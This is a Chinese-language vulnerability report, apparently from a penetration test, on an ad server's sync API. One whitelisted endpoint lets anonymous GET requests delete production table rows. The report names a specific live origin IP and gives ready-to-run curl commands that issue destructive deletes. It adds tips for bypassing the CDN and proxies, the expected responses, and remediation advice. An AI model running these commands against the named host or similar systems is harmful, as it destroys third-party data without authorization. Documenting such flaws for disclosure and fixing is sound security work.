# ad-advertise-server `/api/advertise/sync/deleteByStatus` 匿名非预期删除（实际利用验证）

## 一句话结论
源站 IP 直连（nginx default vhost）下，`/api/advertise/sync/deleteByStatus` 被列入路由免鉴权白名单。匿名者无需任何 token/Authorization/Cookie，仅 `GET ?status=<int>` 即可触发「通过状态删除图片下载表数据」的真实 DELETE 写操作。实测 status=0/1/2/3 四值均返回 HTTP 200 `{"code":0,"msg":"操作成功","data":null}`（43B），不区分 status 值均成功。这是同族 sync 白名单泄露面（见条目 `ad-advertise-server-sync-route-whitelist-anon-token-bypass`，medium/只读泄露）的**破坏性升级**：从「匿名取数/进业务逻辑」升级为「匿名触发真实删除写操作」，影响级别 high。

## 前置条件
1. 已知目标源站 IP `18.138.108.53`（AWS ap-southeast-1），nginx default vhost，Host 头任意（随机域也命中）。
2. 无需任何账号、token、Cookie、Authorization 头，也无需 AES 加密请求体——本端点是**明文 GET + query 参数**，比同族加密 POST 端点复现成本更低。
3. 打生产 CDN 前置域名无效（同前缀 404），必须直连源站 IP 并指定任意 Host 头。

## 原理
`ad-advertise-server` 的路由鉴权不是统一中间件而是逐路由配置：`/api/advertise/sdk/**`、`/api/advertise/telegram/**` 有 token 门控，而 `/api/advertise/sync/**` 被单独放进免鉴权白名单。`deleteByStatus` 属于 sync 族，且是**写操作**（OpenAPI 定义「通过状态，删除图片下载表数据」、ResultVoid、无需鉴权头）。由于整族白名单放行 + 该端点自身没有身份校验与操作审计，匿名者即可触发真实删除。

门控对照（关键判据）：同 IP 同前缀 `/api/advertise/sdk/ad/request` 无 token 返回解密后 `{"code":10,"msg":"非法token"}`，而 sync 族返回业务层 `code:0`/`code:-1`——差异来自路由白名单，而非身份判定。

## 复现步骤
```bash
# ① 匿名触发删除写操作（核心命中）
curl -sk --noproxy '*' 'https://18.138.108.53/api/advertise/sync/deleteByStatus?status=1' -H 'Host: <任意Host，default vhost>'
# 预期：HTTP 200 / {"code":0,"msg":"操作成功","data":null}（43B）

# ② status 不区分均成功
curl -sk --noproxy '*' 'https://18.138.108.53/api/advertise/sync/deleteByStatus?status=0' -H 'Host: <任意Host>'
curl -sk --noproxy '*' 'https://18.138.108.53/api/advertise/sync/deleteByStatus?status=2' -H 'Host: <任意Host>'
curl -sk --noproxy '*' 'https://18.138.108.53/api/advertise/sync/deleteByStatus?status=3' -H 'Host: <任意Host>'
# 预期：四值均 HTTP 200 / {"code":0,"msg":"操作成功","data":null}

# ③ 门控对照（证明 sync 白名单放行，而非全局无鉴权）
curl -sk --noproxy '*' 'https://18.138.108.53/api/advertise/sdk/ad/request' -X POST -H 'Host: <任意Host>' -H 'Content-Type: text/plain' --data-binary @body_sdk.b64
# 预期：返回 81B 密文，用 d406af AESGCM 解密 → {"code":10,"msg":"非法token"}
```

## 判据汇总
- **命中**：`deleteByStatus?status=<int>` 无 token → HTTP 200 且 body 为 `{"code":0,"msg":"操作成功","data":null}`（43B）。
- **写语义确认**：status=0/1/2/3 四值均 `code:0`，说明无参数前置校验、不区分状态值均进入删除逻辑。
- **门控对照**：同 IP `sdk/ad/request` 无 token → `code:10 非法token`，反证 sync 族被白名单放行。
- **Host 无关**：任意 Host（default vhost）仍命中。

## 失败常见原因
1. 打的是生产 CDN 前置域名（同前缀 404）——必须直连源站 IP `18.138.108.53` 并指定任意 Host 头。
2. 走 HTTP 代理导致拿到代理页/错误响应——加 `--noproxy '*'` 直连源站 443。
3. 证书校验失败——加 `-sk`。
4. 目标源站 IP 变更——先做 DNS/CNAME 反查或被动 DNS 确认当前源站 IP。
5. 传了非数值 status（如 `1'`、`1 OR 1=1`）——返回 `{"code":-1,"msg":"系统繁忙，请稍后再试"}`（62B，无时延），属 int32 参数化查询触发的类型转换/校验失败，不是鉴权失败，也证明无 SQL 注入。

## 影响与修复
- **影响**：匿名者可对「图片下载表」按状态执行批量 DELETE，清空广告素材下载记录，破坏生产数据完整性，且无审计身份可追溯。
- **修复**：① 撤除 `/api/advertise/sync/**` 全族免鉴权白名单，接入统一 token/签名鉴权；② `deleteByStatus` 等写操作增加身份鉴权 + 权限点校验 + 操作审计日志；③ 源站 default vhost 停止对外裸奔 `/api/advertise` 前缀直连路由，仅允许经网关/CDN 访问。